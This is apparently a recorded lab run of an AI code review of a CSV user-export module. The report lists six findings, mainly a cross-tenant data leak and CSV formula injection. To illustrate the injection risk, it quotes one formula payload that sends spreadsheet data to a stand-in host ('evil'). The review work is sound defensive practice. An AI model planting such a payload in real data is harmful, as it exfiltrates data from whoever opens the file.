# Step 6 - /code-review high on the injection branch

One recorded run. Model output varies between runs; yours will differ.

| Field | Value |
|---|---|
| Command | `/code-review high lab/users/export.py` |
| Branch | `injection @ d6022fd` |
| Claude Code | 2.1.335 |
| Recorded (UTC) | 2026-12-03T07:02:22Z |
| Wall clock | 30 s |
| Estimated cost | $0.16 (client-side estimate, not a bill) |
| Output tokens | 0 |
| Mode | headless `claude -p`, flags: `--allowedTools Read Grep Glob Bash(git *)` |

## Final report

Review of `lab/users/export.py`, a new file. No CLAUDE.md exists in the repo, so the conventions angle found nothing.

The main problem is that `tenant_id` is never used. The export returns every tenant's users, and the existing test can't catch it because it seeds only one tenant.

6 findings (2 🔴 Important, 4 🟡 Nit):

1. 🔴 Important `lab/users/export.py:11`: A tenant admin who exports their users gets every user from every tenant, including usernames and emails. `export_users_csv` takes `tenant_id` but never uses it: the query is `SELECT id, username, email FROM users ORDER BY id` with no WHERE clause. Fix: use `conn.execute("SELECT id, username, email FROM users WHERE tenant_id = ? ORDER BY id", (tenant_id,))`, the same filtering `repo.find_by_username` does.

   Failure scenario: Tenant 1 has user asha and tenant 2 has user ben. A tenant 1 admin calls export_users_csv(conn, 1) and the CSV includes ben's id, username and email, leaking PII across tenants.

2. 🔴 Important `lab/users/export.py:16`: Usernames and emails go into the CSV unchanged, so a value starting with =, +, - or @ runs as a formula when an admin opens the export in Excel or Sheets (CSV formula injection). Users choose these values at signup and `repo.signup` doesn't restrict them. Fix: if a cell starts with = + - @, a tab or a carriage return, prefix it with a single quote.

   Failure scenario: A user signs up with username `=HYPERLINK("http://evil/?"&A2,"click")` or a DDE payload. The tenant admin opens users.csv in Excel and the formula runs, which can leak data or run commands.

3. 🟡 Nit `tests/test_export.py:6`: The only export test creates users for tenant 1 alone, so it passes even though the export ignores tenant_id. There's no test that another tenant's users are left out. Fix: add a user under tenant 2 and assert the tenant 1 export has only tenant 1's rows.

   Failure scenario: Both users are created with tenant_id=1, so the unfiltered query returns the expected 3 lines and the cross-tenant leak ships with a green test.

4. 🟡 Nit `lab/users/export.py:10`: The docstring says the export is for tenant admins, but nothing in the function or the module checks who is calling. A caller wired to a user-facing endpoint without its own check would hand the user list to any user. Fix: take the requesting user and check they are an admin of `tenant_id`, or state clearly that callers must do this.

   Failure scenario: A route calls export_users_csv(conn, request.tenant_id) for any logged-in user. A regular user downloads every user's email.

5. 🟡 Nit `lab/users/export.py:16`: Reading columns by name (`row["id"]`) only works if the connection's `row_factory` is `sqlite3.Row`. A plain `sqlite3.connect()` connection returns tuples and this line raises TypeError. Fix: unpack the row by position (`for id_, username, email in rows`), or set or check the row_factory inside the function.

   Failure scenario: A caller passes a connection that didn't come from lab.db.connect. `row["id"]` on a tuple raises `TypeError: tuple indices must be integers or slices, not str`.

6. 🟡 Nit `lab/users/export.py:11`: `fetchall()` loads every row into memory and the whole CSV is then built in a StringIO, so a large tenant (or all tenants, given the missing filter) uses memory in proportion to the user count. Fix: iterate the cursor directly and consider streaming the output.

   Failure scenario: A deployment with millions of users calls the export. The process holds every row plus the full CSV string at once, which risks running out of memory.
